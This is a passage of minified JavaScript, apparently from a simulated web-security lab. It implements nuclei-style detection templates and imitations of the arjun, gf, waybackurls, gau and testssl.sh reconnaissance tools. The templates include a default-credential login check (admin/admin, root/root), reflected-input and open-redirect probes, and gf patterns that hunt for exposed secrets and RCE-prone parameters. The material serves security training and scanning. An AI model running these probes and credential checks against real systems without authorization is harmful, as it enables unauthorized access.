`))],["http/exposures/backups",gt("config-backup","Copy of a Configuration File - Detect","high","backup,exposure","A copy of a configuration file is sent as text, because its ending is not run as a program.",Ut(["/config.php.bak","/config.php~","/config.php.old","/config.bak","/qp-config.php.bak"],`
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<?php'
          - 'password'
        condition: or
      - type: status
        status:
          - 200
`))],["http/exposures/files",gt("phpinfo-files","PHPinfo Page - Detect","low","config,exposure,php","A page with phpinfo() shows settings, paths and versions.",Ut(["/phpinfo.php","/info.php","/test.php"],`${on("PHP Version")}
    extractors:
      - type: regex
        part: body
        group: 1
        regex:
          - 'PHP Version (?:</td><td class="v">)?([0-9.]+)'
`))],["http/exposures/files",gt("directory-listing","Directory Listing - Detect","low","exposure,listing","The server lists the files of a folder.",Ut(["/","/uploads/","/files/","/backup/","/images/","/static/","/qp-content/uploads/"],on("<title>Index of /")))],["http/exposures/files",gt("server-status","Apache Server Status - Detect","low","exposure,apache","mod_status shows the requests of other visitors.",Ut("/server-status",on("Apache Server Status")))],["http/exposures/apis",gt("openapi","OpenAPI Description - Detect","info","exposure,api","A description of the API can be read.",Ut(["/swagger.json","/openapi.json","/api/openapi.json","/v2/api-docs","/api/docs"],`
    stop-at-first-match: true

    matchers:
      - type: regex
        part: body
        regex:
          - '"(swagger|openapi)"\\s*:'
`))],["http/exposures/apis",gt("actuator-env","Spring Boot Actuator Environment - Detect","high","exposure,springboot","The settings of a Spring Boot program can be read.",Ut("/actuator/env",on("propertySources")))],["http/misconfiguration",gt("http-missing-security-headers","HTTP Missing Security Headers","info","misconfig,headers,generic","Headers that switch on protection in the browser are missing.",`http:
  - method: GET
    path:
      - "{{BaseURL}}"

    redirects: true
    max-redirects: 3

    matchers-condition: or
    matchers:
${["strict-transport-security","content-security-policy","permissions-policy","x-frame-options","x-content-type-options","referrer-policy","cross-origin-opener-policy"].map(e=>`      - type: dsl
        name: ${e}
        dsl:
          - "!regex('(?i)${e}', header)"
          - "status_code != 301 && status_code != 302"
        condition: and
`).join(`
`)}`)],["http/misconfiguration",gt("cookies-without-httponly","Cookies without HttpOnly - Detect","info","misconfig,cookies","A cookie can be read by scripts.",Ut("/",`
    matchers:
      - type: dsl
        dsl:
          - "len(set_cookie) > 0 && !contains(tolower(set_cookie), 'httponly')"

    extractors:
      - type: kval
        kval:
          - set_cookie
`))],["http/misconfiguration",gt("cors-reflect","CORS Reflects Any Origin","medium","misconfig,cors","The server allows every other site to read answers with cookies.",`http:
  - raw:
      - |
        GET {{Path}} HTTP/1.1
        Host: {{Hostname}}
        Origin: https://{{randstr}}.example

    matchers:
      - type: dsl
        dsl:
          - "contains(tolower(header), 'access-control-allow-origin: https://' + tolower(randstr))"
          - "contains(tolower(header), 'access-control-allow-credentials: true')"
        condition: and
`)],["http/misconfiguration",gt("trace-method","HTTP TRACE Enabled","info","misconfig,methods","The method TRACE sends the request back.",`http:
  - method: TRACE
    path:
      - "{{BaseURL}}"
    headers:
      X-Test: "{{randstr}}"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "{{randstr}}"
      - type: status
        status:
          - 200
`)],["http/technologies",gt("tech-detect","Technology Detection","info","tech,discovery","Names the software behind a site.",`http:
  - method: GET
    path:
      - "{{BaseURL}}"

    redirects: true
    max-redirects: 2

    matchers-condition: or
    matchers:
${[["nginx","header","(?i)server: nginx"],["apache","header","(?i)server: apache"],["ms-iis","header","(?i)server: microsoft-iis"],["php","header","(?i)x-powered-by: php|phpsessid"],["asp.net","header","(?i)x-aspnet-version|asp\\.net"],["express","header","(?i)x-powered-by: express"],["java","header","(?i)jsessionid"],["quillpress","body",'/qp-content/|content="Quillpress'],["girder","body",'content="Girder'],["jquery","body",'jquery[^"]*\\.js']].map(([e,t,s])=>`      - type: regex
        name: ${e}
        part: ${t}
        regex:
          - '${s}'
`).join(`
`)}`)],["http/technologies",gt("server-version","Server Version - Detect","info","tech,version","The header Server names a version.",Ut("/",`
    matchers:
      - type: regex
        part: header
        regex:
          - '(?i)server: [a-z-]+/[0-9]'

    extractors:
      - type: kval
        kval:
          - server
`))],["http/technologies",gt("quillpress-detect","Quillpress - Detect","info","tech,quillpress","Finds the blog system Quillpress and its version.",Ut("/",`
    matchers:
      - type: word
        part: body
        words:
          - '/qp-content/'

    extractors:
      - type: regex
        part: body
        group: 1
        regex:
          - 'content="Quillpress ([0-9.]+)"'
`))],["http/exposed-panels",gt("admin-panel","Admin Login Panel - Detect","info","panel,login","A sign-in page for administrators can be reached.",Ut(["/admin","/admin/login","/administrator/","/qp-login.php","/manager/html"],`
    redirects: true
    max-redirects: 2
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - '(?i)type=["'']?password'
      - type: status
        status:
          - 200
`))],["http/default-logins",gt("basic-default-login","Basic Authentication - Default Login","high","default-login,auth","A page with a browser sign-in accepts a default password.",`http:
  - raw:
      - |
        GET {{Path}} HTTP/1.1
        Host: {{Hostname}}

      - |
        GET {{Path}} HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    attack: pitchfork
    payloads:
      username:
        - admin
        - admin
        - admin
        - root
      password:
        - admin
        - password
        - changeme
        - root
    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - "status_code_1 == 401 && status_code_2 == 200"
`)],["http/vulnerabilities",gt("reflected-input","Reflected Input without Encoding","medium","xss,dast","A parameter comes back in the page as it was sent. Check by hand whether a script would run.",`http:
  - method: GET
    path:
${["q","search","s","name","query","msg"].map(e=>`      - "{{BaseURL}}/?${e}=%3C{{randstr}}%3E"`).join(`
`)}
      - "{{BaseURL}}/search?q=%3C{{randstr}}%3E"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<{{randstr}}>"
      - type: word
        part: content_type
        words:
          - "text/html"
`)],["http/vulnerabilities",gt("open-redirect","Open Redirect","medium","redirect,dast","A parameter decides where the browser goes, also to other sites.",`http:
  - method: GET
    path:
${["next","url","redirect","return","returnUrl","goto","to"].map(e=>`      - "{{BaseURL}}/?${e}=https://interact.example/"`).join(`
`)}
      - "{{BaseURL}}/login?next=https://interact.example/"
      - "{{BaseURL}}/redirect?url=https://interact.example/"

    stop-at-first-match: true

    matchers:
      - type: regex
        part: header
        regex:
          - '(?im)^location:\\s*https?://interact\\.example'
`)]].map(([e,[t,s]])=>[`${e}/${t}.yaml`,s]));var ci=Object.fromEntries(Object.keys(He).map(e=>[e,""])),Ma=e=>e.sh.net.web?.m?.arsenal??{},Ha=(e,t)=>{let s=[];for(let n=0;n<e.length;n+=t)s.push(e.slice(n,n+t));return s};async function ui(e){let{o:t}=lt(e.args.map(m=>({"-oJ":"--oJ","-oT":"--oT","-oB":"--oB"})[m]??m),{"h|help":"bool",u:"str","o|oJ":"str",oT:"str",oB:"str",d:"float",t:"int",w:"str",m:"str",i:"str",T:"float",c:"int",q:"bool","rate-limit":"int",headers:"str",passive:"bool",stable:"bool",include:"str","disable-redirects":"bool",casing:"str"},{on:(m,P)=>new ye(`usage: arjun [-h] [-u URL] [-oJ JSON_FILE] [-oT TEXT_FILE] [-d DELAY] [-t THREADS] [-w WORDLIST] [-m METHOD] [-i IMPORT_FILE]
arjun: error: ${m==="value"?`argument -${P}: expected one argument`:`unrecognized arguments: ${P}`}`,2)});if(t.help||!e.args.length)return e.out(`usage: arjun [-h] [-u URL] [options]

options:
  -h, --help            show this help message and exit
  -u URL                Target URL
  -oJ JSON_FILE         Path for json output file.
  -oT TEXT_FILE         Path for text output file.
  -d DELAY              Delay between requests in seconds. (default: 0)
  -t THREADS            Number of concurrent threads. (default: 5)
  -w WORDLIST           Wordlist file path. (default: the 600 names of parameters.txt)
  -m METHOD             Request method to use: GET/POST/JSON. (default: GET)
  -i IMPORT_FILE        Import target URLs from file.
  -T TIMEOUT            HTTP request timeout in seconds. (default: 15)
  -c CHUNKS             Chunk size. The number of parameters to be sent at once
  -q                    Quiet mode. No output.
  --rate-limit N        Max number of requests to be sent out per second
  --headers HEADERS     Add headers. Separate multiple headers with a new line.
  --include INCLUDE     Include this data in every request.
  --stable              Prefer stability over speed.
  --disable-redirects   disable redirects
`),0;for(let[m,P]of[["passive","--passive"],["oB","-oB"]])if(t[m])throw new ye(`arjun: error: ${P} is not simulated here`,2);let s=e.tty?He:ci,n=(m,P)=>{t.q||e.out(`${{i:s.b+"[*]",g:s.bgrn+"[+]",f:s.bgrn+"[✓]",b:s.bred+"[-]",w:s.byel+"[!]"}[m]}${s.r} ${P}
`)},o=Do;if(t.w){let m=xe(e,t.w);if(m===null)return n("b",`The specified file for parameters doesn't exist: ${t.w}`),1;o=Pe(m).filter(Boolean)}o=[...new Set(o)];let u=[t.u];if(t.i){let m=xe(e,t.i);if(m===null)return n("b","The specified file does not exist"),1;u=Pe(m).filter(Boolean)}if(!u[0])return n("b","No target(s) specified"),1;let i=(t.m??"GET").toUpperCase();if(!["GET","POST","JSON"].includes(i))return n("b",`the method ${i} is not simulated here`),1;t.casing&&(o=o.map(m=>t.casing==="like_this"?m.replace(/([a-z])([A-Z])/g,"$1_$2").toLowerCase():m.replace(/_(\w)/g,(P,O)=>t.casing==="likeThis"?O.toUpperCase():O)));let h=(t.headers??"").split(/\\n|\n/).filter(m=>m.includes(":")).map(m=>[m.slice(0,m.indexOf(":")).trim(),m.slice(m.indexOf(":")+1).trim()]);t.q||e.out(`
    arjun v2.2.7

`);let q={},p=new Ye(e,{via:"arjun",ua:"Mozilla/5.0 (X11; Linux x86_64; rv:83.0) Gecko/20100101 Firefox/83.0",insecure:!0,timeout:t.T??15,threads:t.stable?1:t.t??5,delay:(t.d??0)*1e3,rate:t["rate-limit"]??0,extra:h}),S=(t.include??"").split("&").filter(Boolean).map(m=>[m.split("=")[0],m.split("=").slice(1).join("=")]);for(let[m,P]of u.entries()){if(n("i",`Scanning ${m}/${u.length}: ${P}`),!Oe(P)){n("b",`Skipped ${P} due to errors`);continue}let O=ut(P),y=async b=>{let $=[...S,...Object.entries(b)],w=$.map(([j,D])=>`${encodeURIComponent(j)}=${encodeURIComponent(D)}`).join("&"),A=i==="GET"?{url:P+(w?(P.includes("?")?"&":"?")+w:"")}:i==="POST"?{url:P,method:"POST",body:w,headers:[["Content-Type","application/x-www-form-urlencoded"]]}:{url:P,method:"POST",body:JSON.stringify(Object.fromEntries($)),headers:[["Content-Type","application/json"]]};return t["disable-redirects"]?p.send(A):p.follow(A)};n("i","Probing the target for stability");let C=()=>O.str(6,"abcdefghijklmnopqrstuvwxyz"),N={[C()]:C()},Z={[C()]:C()},_=await y(N),x=await y(Z);if(!_.ok){n("w",`Unable to connect to the target: ${_.error.text}`),n("b",`Skipped ${P} due to errors`);continue}_.status===404&&n("w","Target returned HTTP 404, this may cause problems.");let U=(b,$)=>{let w=ws(b.text);for(let[A,j]of Object.entries($??{}))for(let D of[A,encodeURIComponent(A)].flatMap(ue=>[`?${ue}=${j}`,`&${ue}=${j}`,`${ue}=${j}`]).concat(String(j)))w=w.split(D).join("");return w};n("i","Analysing HTTP response for anomalies");let X=b=>[...b.headers].map(([$])=>$.toLowerCase()).filter($=>$!=="content-length").sort().join(),Y=b=>b.replace(/<[^>]*>/g," ").replace(/\s+/g," ").trim(),H={"http code":_.status===x.status?_.status:null,"http headers":X(_)===X(x)?X(_):null,"redirection location":(_.finalURL??"").split("?")[0]===(x.finalURL??"").split("?")[0]?(_.finalURL??"").split("?")[0]:null,"body length":_.body.length===x.body.length?U(_,N).length:null,plaintext:Y(U(_,N))===Y(U(x,Z))?Y(U(_,N)):null,"number of lines":_.text.split(`
`).length===x.text.split(`
`).length?_.text.split(`
`).length:null},F=(b,$)=>{if(!b.ok)return null;let w=U(b,$);if(H["http code"]!==null&&b.status!==H["http code"])return"http code";if(H["http headers"]!==null&&X(b)!==H["http headers"])return"http headers";if(H["redirection location"]!==null&&(b.finalURL??"").split("?")[0]!==H["redirection location"])return"redirection location";if(H["body length"]!==null&&w.length!==H["body length"])return"body length";if(H.plaintext!==null&&Y(w)!==H.plaintext)return"text length";if(H["number of lines"]!==null&&b.text.split(`
`).length!==H["number of lines"])return"number of lines";for(let[A,j]of Object.entries($))if(b.text.includes(j)&&!ce)return"param name reflection".replace("name",A);return null},V=C(),ne=C(),J=await y({[V]:ne}),ce=J.ok&&J.text.includes(ne);n("i","Logicforcing the URL endpoint");let Q=new Pt(e,e.out),c=[],v=Ha(o,t.c??250),E=0,I=b=>Object.fromEntries(b.map(($,w)=>[$,String(1e5+w*7+O.int(1,5))]));try{let b=async $=>{let w=I($),A=await y(w);if(!F(A,w))return;if($.length===1){let ue=I($),re=await y(ue),G=F(re,ue);G&&(re.keep(),Q.clear(),c.push($[0]),n("f",`parameter detected: ${$[0]}, based on: ${G}`));return}let D=$.length>>1;await b($.slice(0,D)),await b($.slice(D))};for(let $ of v)Q.show(`${s.b}[*]${s.r} Processing chunks: ${++E}/${v.length}`),await b($)}catch(b){throw Q.clear(),b instanceof ht&&e.err(`
Keyboard interrupt
`),b}Q.clear(),c.length?(n("g",`Parameters found: ${c.join(", ")}`),q[P]={params:c,method:i,headers:Object.fromEntries(h)}):n("b","No parameters were discovered."),e.sh.note("arjun",c.join()),v=null}return t.oJ&&Ie(e,t.oJ,JSON.stringify(q,null,4)+`
`),t.oT&&Ie(e,t.oT,Object.entries(q).map(([m,P])=>`${m}${m.includes("?")?"&":"?"}${P.params.map(O=>O+"=1").join("&")}
`).join("")),0}var as=e=>`(^|[?&])(${e})=`,Da={xss:["-iE",as("q|s|search|query|keyword|msg|message|name|title|text|comment|lang|redirect|url|callback|jsonp|id|page|view|error")],sqli:["-iE",as("id|item|product|cat|category|sort|order|orderby|dir|from|to|user|name|search|q|filter|where|table|column|report|page|limit|offset")],ssrf:["-iE",as("url|uri|link|src|source|dest|target|host|domain|proxy|fetch|feed|img|image|callback|webhook|next|site|html|data|load|path")],redirect:["-iE",as("next|url|redirect|redirect_uri|redirect_url|return|returnurl|return_to|goto|to|target|dest|destination|continue|out|link|forward")],lfi:["-iE",as("file|filename|path|dir|folder|page|include|inc|template|tpl|doc|document|download|read|lang|view|style|root")],idor:["-iE",as("id|uid|user|user_id|account|account_id|number|order|order_id|no|doc|key|invoice|invoice_id|profile|edit|report|group|email")],ssti:["-iE",as("template|tpl|preview|name|content|view|id|activity|redirect|msg|subject")],rce:["-iE",as("cmd|exec|command|execute|ping|query|jump|code|reg|do|func|arg|option|load|process|step|read|run|host|ip|daemon|upload|dir|download|log")],debug:["-iE",as("debug|test|admin|access|dbg|edit|grant|clone|create|disable|enable|root|shell|config|trace|verbose")],urls:["-oriE",`https?://[^"'> ]+`],secrets:["-HnriE",`(api[_-]?key|secret|token|passw(or)?d|authorization)["' ]*[:=]["' ]*[A-Za-z0-9_\\-./+=]{6,}`],jwt:["-oE","ey[A-Za-z0-9_-]{8,}\\.ey[A-Za-z0-9_-]+\\.[A-Za-z0-9_-]*"],"interesting-files":["-iE","\\.(bak|old|sql|zip|tar|gz|env|log|conf|config|ini|yml|yaml|json|xml|csv|key|pem|swp)(\\?|$)"]},di=()=>Object.fromEntries(Object.entries(Da).map(([e,[t,s]])=>[`${e}.json`,JSON.stringify({flags:t,pattern:s},null,4)+`
`]));async function pi(e){let{o:t,rest:s}=Ct(e.args,{list:"bool",dump:"bool",save:"bool"},{code:2,usage:`Usage of gf:
  -dump
    	prints the grep command rather than executing it
  -list
    	list available patterns
  -save
    	save a pattern (e.g: gf -save pat-name -Hnri 'search-pattern')`}),n=`${e.who.home}/.gf`,o=e.vfs.tryGet(n);if(t.list){for(let y of[...o?.c?.keys()??[]].sort())/\.json$/.test(y)&&e.out(y.replace(/\.json$/,"")+`
`);return 0}if(t.save){let[y,C,N]=s;return y?N?(o||e.vfs.mkdir(n,e.who,{parents:!0}),Ie(e,`${n}/${y}.json`,JSON.stringify({flags:C,pattern:N},null,4)+`
`),0):(e.err(`pattern cannot be empty
`),1):(e.err(`name cannot be empty
`),1)}let u=s[0],i=s[1]??".",h=u?xe(e,`${n}/${u}.json`):null;if(h===null)return e.err(`no such pattern
`),1;let q;try{q=JSON.parse(h)}catch{return e.err(`pattern file '${n}/${u}.json' is malformed: invalid character
`),1}let p=q.pattern??(q.patterns?`(${q.patterns.join("|")})`:"");if(!p)return e.err(`pattern file '${n}/${u}.json' contains no pattern(s)
`),1;if(t.dump)return e.out(`grep ${q.flags??""} "${p}" ${i}
`),0;let S=q.flags??"",m=at(p,(S.includes("i")?"i":"")+"g");if(!m)return e.err(`grep: Invalid regular expression
`),2;let P=0,O=(y,C)=>{Pe(y).forEach((N,Z)=>{m.lastIndex=0;let _=[...N.matchAll(m)];if(!_.length)return;P++;let x=C&&(S.includes("H")||S.includes("r"))?`${C}:`:"",U=S.includes("n")?`${Z+1}:`:"";if(S.includes("o"))for(let X of _)e.out(x+U+X[0]+`
`);else e.out(x+U+N+`
`)})};if(s[1]===void 0&&e.stdin!=null)O(e.stdin,"");else{let y=(C,N)=>{let Z=e.vfs.tryGet(C,{who:e.who});if(!Z){e.err(`grep: ${N}: No such file or directory
`);return}if(Z.t==="d"){for(let _ of[...Z.c.keys()].sort())y(`${C}/${_}`,`${N}/${_}`);return}if(Z.t==="f"&&!Z.bin)try{O(e.vfs.read(C,e.who),N)}catch{}};y(e.abs(i),i)}return P?0:1}var fi=e=>(Ma(e).archive??[]).map(t=>typeof t=="string"?{url:t}:t).map(t=>({status:200,type:"text/html",at:"2024-03-11",...t,u:Oe(t.url)})).filter(t=>t.u),On=e=>e.trim().toLowerCase().replace(/^https?:\/\//,"").replace(/[/:].*$/,"").replace(/^\*\./,"");async function hi(e){let{o:t,rest:s}=Ct(e.args,{dates:"bool","no-subs":"bool","get-versions":"bool",h:"bool",help:"bool"},{usage:`Usage of waybackurls:
  -dates
    	show date of fetch in the first column
  -no-subs
    	don't include subdomains of the target domain`});if(t.h||t.help)return e.err(`Usage of waybackurls:
  -dates
    	show date of fetch in the first column
  -get-versions
    	list URLs for crawled versions of input URL(s)
  -no-subs
    	don't include subdomains of the target domain
`),0;if(t["get-versions"])return e.err(`waybackurls: -get-versions is not simulated here
`),1;let n=s.length?s:Pe(e.stdin??""),o=new Set;for(let u of n){let i=On(u);if(i){await e.wait(e.term?.erase?700:0);for(let h of fi(e))(h.u.hostname===i||!t["no-subs"]&&h.u.hostname.endsWith("."+i))&&!o.has(h.url)&&(o.add(h.url),e.out((t.dates?`${h.at}T00:00:00Z `:"")+h.url+`
`))}}return e.sh.note("archive",n.map(On).join()),0}async function mi(e){let{o:t,rest:s}=lt(e.args,{blacklist:"many",config:"str",fc:"many",fp:"bool",from:"str",ft:"many",json:"bool",mc:"many",mt:"many",o:"str",providers:"many",proxy:"str",retries:"int",subs:"bool",threads:"int",timeout:"int",to:"str",verbose:"bool",version:"bool","h|help":"bool"},{on:(O,y)=>new ye(O==="value"?`flag needs an argument: --${y}`:`unknown flag: ${y}`,1)});if(t.version)return e.out(`gau version: 2.2.4
`),0;if(t.help)return e.out(`Usage of gau:
      --blacklist strings   list of extensions to skip
      --fc strings          list of status codes to filter
      --fp                  remove different parameters of the same endpoint
      --from string         fetch urls from date (format: YYYYMM)
      --ft strings          list of mime-types to filter
      --json                output as json
      --mc strings          list of status codes to match
      --mt strings          list of mime-types to match
      --o string            filename to write results to
      --providers strings   list of providers to use (wayback,commoncrawl,otx,urlscan)
      --subs                include subdomains of target domain
      --to string           fetch urls to date (format: YYYYMM)
      --verbose             show verbose output
      --version             show gau version
`),0;let n=O=>(t[O]??[]).flatMap(y=>y.split(",")),o=n("blacklist"),u=n("fc"),i=n("mc"),h=n("ft"),q=n("mt"),p=O=>O.at.replace(/-/g,"").slice(0,6),S=s.length?s:Pe(e.stdin??""),m=[],P=new Set;for(let O of S){let y=On(O);if(y){await e.wait(e.term?.erase?700:0);for(let C of fi(e)){if(!(C.u.hostname===y||t.subs&&C.u.hostname.endsWith("."+y)))continue;let N=/\.(\w+)$/.exec(C.u.path)?.[1];if(N&&o.includes(N)||u.includes(String(C.status))||i.length&&!i.includes(String(C.status))||h.includes(C.type)||q.length&&!q.includes(C.type)||t.from&&p(C)<t.from||t.to&&p(C)>t.to)continue;let Z=t.fp?`${C.u.host}${C.u.path}?${C.u.query.split("&").map(x=>x.split("=")[0]).sort()}`:C.url;if(P.has(Z))continue;P.add(Z);let _=t.json?JSON.stringify({url:C.url}):C.url;e.out(_+`
`),m.push(_)}}}return t.o&&Ie(e,t.o,m.map(O=>O+`
`).join("")),e.sh.note("archive",S.map(On).join()),0}async function $o(e){let{o:t,rest:s}=lt(e.args,{"h|help":"bool","v|version":"bool","p|protocols":"bool","s|std":"bool","f|fs":"bool","S|server-defaults":"bool","P|server-preference":"bool","h|header|headers":"bool","U|vulnerable":"bool","e|each-cipher":"bool","E|cipher-per-proto":"bool","c|client-simulation":"bool","g|grease":"bool",heartbleed:"bool",robot:"bool","t|starttls":"str",file:"str",quiet:"bool",color:"str",fast:"bool",warnings:"str",openssl:"str","openssl-timeout":"int",sneaky:"bool",wide:"bool",logfile:"str",jsonfile:"str",csvfile:"str",htmlfile:"str",ip:"str",severity:"str",parallel:"bool"},{on:(c,v)=>new ye(`
Fatal error: ${c==="value"?`no value for option "${v}"`:`unrecognized option "${v}"`}

Try "testssl.sh --help"
`,253)});if(t.version)return e.out(`testssl.sh version 3.2 (simulated)
`),0;for(let[c,v]of[["fs","-f, --fs"],["server-preference","-P, --server-preference"],["each-cipher","-e, --each-cipher"],["cipher-per-proto","-E, --cipher-per-proto"],["client-simulation","-c, --client-simulation"],["grease","-g, --grease"],["heartbleed","--heartbleed"],["robot","--robot"],["starttls","-t, --starttls"],["file","--file"],["severity","--severity"],["htmlfile","--htmlfile"]])if(t[c])throw new ye(`
Fatal error: ${v} is not simulated here
`,253);let n=s[0];if(e.args.includes("--help")||!n)return e.out(`
     "testssl.sh [options] <URI>"    or    "testssl.sh <options>"

"testssl.sh <options>", where <options> is:
     --help                        what you're looking at
     --version                     displays version

"testssl.sh [options] <URI>", where <URI> is host|host:port|URL and [options] is/are:
     -p, --protocols               checks TLS/SSL protocols
     -s, --std                     tests standard cipher categories by strength
     -S, --server-defaults         displays the server's default picks and certificate info
     -h, --header, --headers       tests HSTS, server/app banner, security headers, cookie, reverse proxy
     -U, --vulnerable              tests what can be seen from protocols and compression (BEAST, POODLE, BREACH)
     --quiet                       don't output the banner
     --color <0|1|2|3>             0: no colour
     --jsonfile, --csvfile, --logfile <file>

Not simulated in this lab: the list of single ciphers, forward secrecy groups, client simulation, attacks on the TLS library
(Heartbleed, ROBOT, ...). They need the real protocol on the wire.

`),n?0:1;let o=Oe(/^https?:\/\//.test(n)?n.replace(/^http:/,"https:"):"https://"+n);if(!o)return e.err(`
Fatal error: URI missing
`),253;let u=e.sh.net.web,i=u?.resolve(o.hostname),h=e.tty&&t.color!=="0"?He:ci,q=[],p="",S=c=>{e.out(c),p+=c.replace(/\x1b\[[\d;]*m/g,"")},m=c=>`${h.grn}${c}${h.r}`,P=c=>`${h.bred}${c}${h.r}`,O=c=>`${h.byel}${c}${h.r}`,y=(c,v,E)=>q.push({id:c,ip:`${o.hostname}/${i}`,port:String(o.port),severity:v,finding:E});if(t.quiet||S(`
#####################################################################
  testssl.sh version 3.2 (simulated for this lab)
#####################################################################

`),!i)return S(`
Fatal error: No IPv4/IPv6 address(es) for "${o.hostname}" available

`),246;let C={host:o.hostname,port:o.port,tls:!0,via:"testssl",insecure:!0,internal:!0},N=(c,v=["http/1.1"])=>u.exchange({...C,offer:c,alpn:v}),Z=e.sh.now(),_=await N(["1.0","1.1","1.2","1.3"]);if(_.error)return S(`${_.error.code==="refused"||_.error.code==="timeout"?`Fatal error: Can't connect to '${i}:${o.port}'
Make sure a firewall is not between you and your scanning target!`:`${i}:${o.port} doesn't seem to be a TLS/SSL enabled server`}

`),_.error.code==="tls"?252:246;let x=Ze("%Y-%m-%d %H:%M:%S",Z);S(` Start ${x}        -->> ${i}:${o.port} (${o.hostname}) <<--

 rDNS (${i}):${" ".repeat(Math.max(1,14-i.length))}--
 Service detected:       HTTP

`);let U=t.protocols||t.std||t["server-defaults"]||t.headers||t.vulnerable,X=c=>!U||t[c],Y={};for(let c of["1.0","1.1","1.2","1.3"])Y[c]=!(await N([c])).error,await e.wait(e.term?.erase?160:0);let H=(await N(["1.2","1.3"],["h2","http/1.1"])).tls,F=(await N(["1.2","1.3"],["http/1.1"])).tls;if(X("protocols")){S(`${h.b} Testing protocols via sockets except NPN+ALPN ${h.r}

 SSLv2      ${m("not offered (OK)")}
 SSLv3      ${m("not offered (OK)")}
 TLS 1      ${Y["1.0"]?O("offered (deprecated)"):"not offered"}
 TLS 1.1    ${Y["1.1"]?O("offered (deprecated)"):"not offered"}
 TLS 1.2    ${Y["1.2"]?m("offered (OK)"):P("not offered")}
 TLS 1.3    ${Y["1.3"]?`${m("offered (OK)")}: final`:"not offered and downgraded to a weaker protocol"}
 NPN/SPDY   not offered
 ALPN/HTTP2 ${H?.alpn==="h2"?`${m("h2")}, `:""}${F?.alpn?"http/1.1 (offered)":H?.alpn?"":"not offered"}

`);for(let[c,v]of[["1.0","TLS1"],["1.1","TLS1_1"]])y(v,Y[c]?"LOW":"INFO",Y[c]?"offered (deprecated)":"not offered");y("TLS1_2",Y["1.2"]?"OK":"MEDIUM",Y["1.2"]?"offered":"not offered"),y("TLS1_3",Y["1.3"]?"OK":"INFO",Y["1.3"]?"offered with final":"not offered")}let V=Y["1.0"]||Y["1.1"];X("std")&&(S(`${h.b} Testing cipher categories ${h.r}

 NULL ciphers (no encryption)                      ${m("not offered (OK)")}
 Anonymous NULL Ciphers (no authentication)        ${m("not offered (OK)")}
 Export ciphers (w/o ADH+NULL)                     ${m("not offered (OK)")}
 LOW: 64 Bit + DES, RC[2,4], MD5 (w/o export)      ${m("not offered (OK)")}
 Obsoleted CBC ciphers (AES, ARIA etc.)            ${V?O("offered"):"not offered"}
 Forward Secrecy strong encryption (AEAD ciphers)  ${Y["1.2"]||Y["1.3"]?m("offered (OK)"):P("not offered")}

`),y("cipherlist_OBSOLETED",V?"LOW":"INFO",V?"offered":"not offered"));let ne=_.cert,J=_.problem;if(X("server-defaults")){let c=e.sh.now(),v=Math.floor((ne.to-c)/864e5),E=ne.san??[],I=A=>Ze("%Y-%m-%d %H:%M",A),b=!J||J.kind!=="name"?`${m("Ok via SAN")}${E.some(A=>A.startsWith("*."))?" wildcard":""}`:P("certificate does not match supplied URI"),$=J&&J.kind!=="name"&&J.kind!=="expired"?P(`NOT ok (${ne.self?"self signed":/missing|unable to get local/.test(J.text)||ne.missing?"chain incomplete":"self signed CA in chain"})`):m("Ok"),w=v<0?P("expired"):v<30?O(`expires < 30 days (${v})`):m(`${v} >= 30 days`);S(`${h.b} Testing server defaults (Server Hello) ${h.r}

 Negotiated protocol          TLSv${_.tls.version}
 Negotiated cipher            ${_.tls.cipher}, 253 bit ECDH (X25519)
 Signature Algorithm          ${/RSA/.test(ne.key??"")?"SHA256 with RSA":"ECDSA with SHA384"}
 Server key size              ${ne.key?.replace("EC P-","EC ")} bits
 Serial                       ${ne.serial?.toUpperCase()} (OK: length ${(ne.serial?.length??0)/2})
 Common Name (CN)             ${ne.cn} 
 subjectAltName (SAN)         ${E.length?E.join(" "):P("missing (NOT ok) -- Browsers are complaining")}
 Trust (hostname)             ${b}
 Chain of trust               ${$}
 Certificate Validity (UTC)   ${w} (${I(ne.from)} --> ${I(ne.to)})
 Issuer                       ${ne.issuer?.cn}${ne.issuer?.o?` (${ne.issuer.o} from ${ne.issuer.c??"--"})`:""}

`),y("cert_commonName","OK",ne.cn),y("cert_subjectAltName",E.length?"INFO":"HIGH",E.join(" ")||"none"),y("cert_trust",!J||J.kind!=="name"?"OK":"HIGH",J?.kind==="name"?"certificate does not match supplied URI":"Ok via SAN"),y("cert_chain_of_trust",J&&J.kind!=="name"&&J.kind!=="expired"?"CRITICAL":"OK",J&&J.kind!=="name"?J.text:"passed"),y("cert_expirationStatus",v<0?"CRITICAL":v<30?"MEDIUM":"OK",v<0?"expired":`${v} days`)}let Q=await new Ye(e,{via:"testssl",ua:"TLS tester from https://testssl.sh/",insecure:!0,extra:[["Accept","text/*"],["Accept-Encoding","gzip"]],gzip:!1}).send({url:`https://${o.host}${o.target}`});if(X("headers")&&Q.ok){let c=A=>Q.headers.get(A),v=c("strict-transport-security"),E=+(/max-age=(\d+)/i.exec(v??"")?.[1]??0),I=Q.headers.all("set-cookie"),b=I.filter(A=>/;\s*secure/i.test(A)).length,$=I.filter(A=>/;\s*httponly/i.test(A)).length,w=["x-frame-options","x-content-type-options","content-security-policy","referrer-policy","permissions-policy","cross-origin-opener-policy"].filter(A=>c(A));S(`${h.b} Testing HTTP header response @ "${o.target}" ${h.r}

 HTTP Status Code             ${Q.status} ${Q.reason}${c("location")?`, redirecting to "${c("location")}"`:""}
 Strict Transport Security    ${v?`${E>=15552e3?m(`${Math.floor(E/86400)} days`):O(`${Math.floor(E/86400)} days=${E} s is too short ( >= 15552000 seconds recommended)`)}=${E} s, ${/includesubdomains/i.test(v)?"includeSubDomains":"just this domain"}${/preload/i.test(v)?", preload":""}`:O("not offered")}
 Public Key Pinning           --
 Server banner                ${c("server")??'(no "Server" line in header, interesting!)'}
 Application banner           ${c("x-powered-by")?O(c("x-powered-by")):"--"}
